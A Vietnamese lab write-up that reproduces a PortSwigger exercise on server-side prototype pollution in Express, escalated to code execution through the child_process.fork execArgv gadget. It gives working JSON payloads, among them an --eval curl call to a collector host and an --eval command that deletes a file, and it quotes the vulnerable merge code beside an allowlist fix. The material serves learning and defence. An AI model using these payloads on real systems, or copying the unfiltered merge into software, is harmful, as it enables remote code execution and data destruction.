# Lab: Remote code execution via server-side prototype pollution (Bản tiếng Việt)

> **PortSwigger Web Security Academy — PRACTITIONER** · tái hiện white-box (Node.js/Express + Docker)
>
> **Format lab gốc:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Mục tiêu:** ô nhiễm `Object.prototype` qua lệnh merge JSON của form đổi địa chỉ, rồi leo thang bằng gadget **`execArgv`** của `child_process.fork()` phía admin panel để chạy `rm /home/carlos/morale.txt`.
> **Tài khoản:** `wiener:peter` — lab này cấp sẵn quyền admin, nên toàn bộ bài tập xoay quanh gadget RCE.
> **Kiến thức nền:** [Server-side prototype pollution](https://portswigger.net/web-security/prototype-pollution/server-side).

Bản tái hiện white-box của chính ứng dụng kiểu blog trong lab gốc: form địa chỉ POST JSON phẳng vào một merge đệ quy **không lọc key** (nguồn ô nhiễm), và admin panel chạy "maintenance jobs" bằng cách **fork** từng script job (sink RCE). Một collector cục bộ nhỏ thay cho Burp Collaborator.

---

## 1. TL;DR — chạy nhanh

```bash
docker compose up -d --build
```

| Service | URL | Vai trò |
|---|---|---|
| `lab` | http://localhost:4700 | server **lỗ hổng** (`server.js`) — tấn công mục tiêu này |
| `lab-secure` | http://localhost:4701 | bản **đã vá** (`secure-server.js`) — payload vô hiệu |
| `collector` | http://localhost:4702/logs | thay thế Burp Collaborator (ghi lại mọi method + path; `/reset` để xóa) |

Tài khoản: `wiener:peter`.

```bash
py tests\verify_rce.py   # toàn bộ chuỗi tấn công, thuần stdlib Python
```

> ⚠ **Pin phiên bản là điều kiện sống còn** (đã kiểm chứng thực nghiệm): `node:14-alpine` + `express 4.17.1` chính xác. Trên Node 20 / Express 4.21+ cả hai gadget đều đã được vá và lab **không giải được** — đó cũng là một bài học. Ô nhiễm nằm trong bộ nhớ tiến trình: `docker compose restart lab` sẽ reset (lưu ý restart không khôi phục file `morale.txt` đã xóa; verify script sẽ tự khôi phục để chạy lại được nhiều lần).

---

## 2. Thử thách

Lab dạy trọn vòng đời ô nhiễm prototype phía server: **dò tìm → ô nhiễm → vũ khí hóa**.

1. **Dò tìm trước.** Bạn không nhìn thấy bộ nhớ server, nên phải chứng minh ô nhiễm bằng một tác động phụ **nhìn được**. Express đọc setting `json spaces` qua nguyên mẫu (prototype chain), nên ô nhiễm `Object.prototype["json spaces"]` khiến mọi response `res.json()` in ra với độ thụt lề đúng bằng con số bạn đặt.
2. **Tìm sink.** Admin panel chạy maintenance jobs (`db-cleanup`, `fs-cleanup`) bằng `child_process.fork()` cho từng script. Node chuẩn hóa tham số `options` bị thiếu thành `{}` rồi đọc `options.execArgv` **qua prototype chain**. Ô nhiễm `Object.prototype.execArgv = ["--eval=<code>"]` khiến mọi tiến trình con được fork chạy `<code>` ngay khi khởi động *thay vì* chạy script job — đó là thực thi mã tùy ý trong tiến trình con.
3. **Chứng minh out-of-band, rồi khai thác.** Trỏ `--eval` vào collector trước (tương đương bước Burp Collaborator) để chứng minh code thật sự chạy; sau đó đổi payload thành `rm /home/carlos/morale.txt`.

Dấu hiệu đặc trưng của lab gốc được tái hiện y hệt: sau khi ô nhiễm `execArgv`, **cả hai maintenance jobs đều báo thất bại** — vì code `--eval` đã thay thế script job, nên tiến trình con không bao giờ gửi IPC message "success" — trong khi payload vẫn lặng lẽ chạy. Đừng để trạng thái "failed" đánh lừa bạn nghĩ ô nhiễm không work.

---

## 3. Giải từng bước (bám sát solution chính thức)

### Bước 1 — đăng nhập và khảo sát

Đăng nhập `wiener:peter`, mở **My account** và cập nhật địa chỉ ngay trên trình duyệt — Burp cho thấy form POST JSON phẳng tới `/my-account/change-address`.

### Bước 2 — chạy jobs nền (baseline)

Vào **admin panel** — có form *Run maintenance jobs* với hai checkbox (`db-cleanup`, `fs-cleanup`). Gửi `POST /admin/jobs` và thấy cả hai job chạy thành công.

### Bước 3 — gadget dò tìm (json spaces)

Gửi request đổi địa chỉ với body thô ô nhiễm `json spaces`:

```json
{"address_line_1":"X","__proto__":{"json spaces":10}}
```

Response JSON in ra thụt lề 10 spaces — `Object.prototype` đã bị ô nhiễm. (Lab này không lọc đầu vào: `__proto__` chạy thẳng.)

### Bước 4 — probe RCE tới collector (bước Burp Collaborator)

Ô nhiễm `execArgv` bằng payload curl tới collector:

```json
{"address_line_1":"X","__proto__":{"execArgv":["--eval=require('child_process').execSync('curl -d execargv-rce-confirmed http://collector:8888/execargv')"]}}
```

Gửi lại `POST /admin/jobs`. Chú ý **cả hai job lần này đều thất bại** — script job không hề chạy. Mở http://localhost:4702/logs: collector ghi nhận `POST /execargv` với body `execargv-rce-confirmed` — code của bạn đã chạy trong tiến trình job được fork.

### Bước 5 — khai thác: xóa /home/carlos/morale.txt

Đổi payload sang lệnh xóa file rồi chạy lại jobs:

```json
{"address_line_1":"X","__proto__":{"execArgv":["--eval=require('child_process').execSync('rm /home/carlos/morale.txt')"]}}
```

Jobs lại "thất bại" — nhưng `/home/carlos/morale.txt` đã biến mất. Vào lại trang chủ: banner **Solved** xuất hiện. (Script verify còn chứng minh thêm bằng `docker exec pp-rce-lab ls /home/carlos/` — thư mục rỗng.)

Transcript thô của toàn bộ chuỗi, chụp từ lab thật: [evidence/raw-rce-transcript.txt](evidence/raw-rce-transcript.txt).

> ⚠ Vì sao jobs "fail": với `--eval` bị chèn vào, tiến trình con được fork chạy payload ngay khi khởi động và không bao giờ thực thi script job, nên IPC message `{task, success:true}` không bao giờ tới và runner đánh dấu job là failed. Trùng khớp với lab gốc, nơi các job báo lỗi trong khi payload vẫn chạy.

---

## 4. White-box: code lỗ hổng

Tất cả nằm trong [`server.js`](server.js). **Nguồn** — merge đệ quy không lọc key (nguyên văn):

```js
function isMergeable(v) { return v !== null && typeof v === 'object' && !Array.isArray(v); }
function merge(dst, src) {
  for (const k of Object.keys(src)) {
    if (isMergeable(src[k])) { dst[k] = dst[k] || {}; merge(dst[k], src[k]); }
    else { dst[k] = src[k]; }
  }
}

app.post('/my-account/change-address', (req, res) => {
  ...
  merge(user, req.body);   // ⚠ "__proto__" chỉ là một key bình thường ở đây
  res.json({ ... });       // response JSON = sink dò tìm json-spaces
});
```

Vì sao bị ô nhiễm: `express.json()` giữ key `"__proto__"` thô như một **own data property** (ngữ nghĩa JSON.parse — setter không bao giờ được gọi). Trong merge, `k = "__proto__"`, `isMergeable(src[k])` true, và `dst[k] = dst[k] || {}` khiến `dst["__proto__"]` resolves về nguyên mẫu của `dst` — tức `Object.prototype` — rồi chính nó được truyền vào làm đích của bước đệ quy. Key của attacker nằm thẳng lên `Object.prototype`. Chính pattern `dst[k] = dst[k] || {}` biến phép đọc qua prototype chain thành nguyên tử ghi toàn cục.

**Sink** — runner của maintenance jobs (lõi nguyên văn):

```js
function runJob(task) {
  ...
  child = fork(path.join(__dirname, 'jobs', task + '.js'));  // ⚠ KHÔNG có options object
  ...
  child.on('message', (msg) => { finish(true, ...); });      // IPC message thành công
  child.on('exit', (code) => { finish(false, ...); });       // không có message -> failed
}
```

`fork(path)` chuẩn hóa `options` bị thiếu thành `{}` rồi đọc `options.execArgv` qua prototype chain, nên `Object.prototype.execArgv` bị ô nhiễm trở thành argv của tiến trình con: `node --eval=<code của bạn> /app/jobs/<task>.js ...`. Code `--eval` chạy thay cho script.

Luồng dữ liệu tấn công:

```
attacker
   │  POST /my-account/change-address
   │  {"__proto__":{"execArgv":["--eval=require('child_process')..."]}}
   ▼
merge(user, req.body)
   └─ dst["__proto__"] || {}  ->  Object.prototype        (NGUỒN: ô nhiễm)
   ▼
POST /admin/jobs  ->  runJob(task)
   └─ fork('/app/jobs/db-cleanup.js')                     (SINK: không có options object)
        └─ options.execArgv  ->  Object.prototype.execArgv (đọc qua prototype chain)
             └─ argv tiến trình con: node --eval=<payload> /app/jobs/db-cleanup.js
                  ├─ payload chạy (curl collector / rm file)
                  └─ script job không chạy -> không có IPC message -> "failed"
```

Hai phép đọc độc lập khiến pin phiên bản là điều kiện sống còn (kiểm chứng thực nghiệm, xem §1):

| Phép đọc | Hoạt động trên | Đã vá trên |
|---|---|---|
| `res.json()` đọc setting `json spaces` qua `Object.prototype` | express 4.17.1 | express 4.21+ |
| `fork()` đọc `options.execArgv` qua prototype chain | node 14.21.3 | node 20+ |

---

## 5. Cách khắc phục

Nguyên nhân gốc: **key do người dùng kiểm soát được merge vào object thường qua ghi prototype chain** — không allowlist, không từ chối `__proto__`. Cách vá phải nằm ở nguồn: [`secure-server.js`](secure-server.js) (port **4701**) chỉ copy các trường địa chỉ đã biết:

```js
const ADDRESS_FIELDS = ['address_line_1', 'address_line_2', 'city', 'postcode', 'country'];

function updateAddress(user, body) {
    for (const field of ADDRESS_FIELDS) {
        if (typeof body[field] === 'string') {
            user[field] = body[field];
        }
    }
}
```

Kết quả quan sát được:

| Đầu vào tấn công | Lỗ hổng (4700) | Đã vá (4701) |
|---|---|---|
| `{"__proto__":{"json spaces":10}}` | response in thụt lề (ô nhiễm) | response giữ nguyên compact |
| `{"__proto__":{"execArgv":["--eval=...curl..."]}}` + chạy jobs | jobs "fail", collector ghi nhận (**RCE**) | jobs thành công, collector im lặng |

Phòng thủ sâu cho production, theo hướng dẫn [Preventing vulnerabilities](https://portswigger.net/web-security/prototype-pollution/preventing) của PortSwigger:

- Từ chối key `__proto__` / `constructor` / `prototype` ngay tại biên (hoặc tốt hơn: không bao giờ merge key tùy ý — dùng allowlist như ở đây).
- Dùng `Map` thay object thường cho kho theo key; dùng `Object.create(null)` cho dictionary.
- Kiểm tra input không tin cậy theo schema trước khi chạm vào object nội bộ.
- Luôn cập nhật runtime — chính hai gadget trong lab này (`json spaces`, `execArgv`) đã được vá trên Node.js và Express hiện đại, nên image này cố tình pin phiên bản cũ.

---

## 6. Checklist học tập

- [ ] Giải thích vì sao `express.json()` giữ `"__proto__"` như own data property, và vì sao điều đó quan trọng với merge.
- [ ] Giải thích cách pattern `dst[k] = dst[k] || {}` ghi lên `Object.prototype`.
- [ ] Dùng gadget `json spaces` để dò ô nhiễm phía server qua thay đổi nhìn được trong response.
- [ ] Giải thích vì sao `fork()` không có options object đọc `execArgv` qua prototype chain.
- [ ] Giải thích vì sao maintenance jobs "fail" trong khi payload vẫn chạy.
- [ ] Chuỗi ô nhiễm → chứng minh OOB (collector) → xóa file, và xác minh ở tầng filesystem chứ không chỉ ở UI.
- [ ] Chứng minh merge allowlist trong `secure-server.js` vô hiệu hóa cả gadget dò tìm lẫn gadget RCE.

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../../README.md). Nguồn: PortSwigger Web Security Academy — [Remote code execution via server-side prototype pollution](https://portswigger.net/web-security/prototype-pollution/server-side/lab-remote-code-execution-via-server-side-prototype-pollution).*
